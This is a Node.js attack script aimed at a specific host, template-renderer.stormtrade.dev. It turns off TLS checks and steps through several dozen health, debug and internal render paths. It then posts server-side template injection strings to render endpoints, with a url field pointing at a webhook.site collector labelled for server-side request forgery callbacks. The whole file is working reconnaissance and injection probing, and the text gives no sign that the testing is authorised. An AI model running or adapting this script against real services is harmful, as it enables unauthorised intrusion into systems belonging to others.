process.env.NODE_TLS_REJECT_UNAUTHORIZED='0';
const https=require('https');
const WH='https://webhook.site/63003dd0-9563-4a62-bf48-5987e02d7a7e/render-ssrf2';
const H='template-renderer.stormtrade.dev';
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
function req(tag,host,method,path,body,headers){
 return new Promise(res=>{
  const opts={host,port:443,path,method,rejectUnauthorized:false,headers:Object.assign({'user-agent':'Mozilla/5.0','accept':'*/*'},headers||{})};
  if(body)opts.headers['content-type']=opts.headers['content-type']||'application/json';
  const r=https.request(opts,resp=>{let d='';resp.on('data',c=>d+=c);resp.on('end',()=>{
    const hd=['server','x-powered-by','content-type','allow','www-authenticate','x-request-id'].map(k=>k+':'+(resp.headers[k]||'-')).join(' ');
    console.log('PROBE',tag,method,path,'STATUS',resp.statusCode,'LEN',d.length,hd,'BODY',d.slice(0,220).replace(/\n/g,' '));res();});});
  r.on('error',e=>{console.log('PROBE',tag,'ERR',String(e).slice(0,140));res();});
  r.setTimeout(15000,()=>{r.destroy();console.log('PROBE',tag,'TIMEOUT');res();});
  if(body)r.write(typeof body==='string'?body:JSON.stringify(body));
  r.end();
 });
}
(async()=>{
 const paths=['/healthz','/readyz','/livez','/ping','/status','/info','/build','/debug/pprof/','/debug/pprof/goroutine?debug=1','/actuator/health','/health/live','/health/ready','/render','/render/','/render/template','/template','/templates','/template/render','/v1/render','/v1/template','/api/render','/internal/render','/html','/pdf','/png','/image','/og-image','/certificates','/certificate','/positions','/position','/share','/webhook','/hooks','/jobs','/preview','/satori','/svg'];
 for(const p of paths){await req('GET',H,'GET',p);await sleep(1000);}
 const ssti='{{7*7}} ${7*7} <%= 7*7 %> #set($x=7*7)$x';
 for(const p of ['/render','/template','/html','/v1/render','/internal/render','/render/template']){
  await req('POST',H,'POST',p,{template:ssti,html:ssti,text:ssti,url:WH});await sleep(1000);
 }
 await req('GET',H,'GET','/healthz'); 
})();
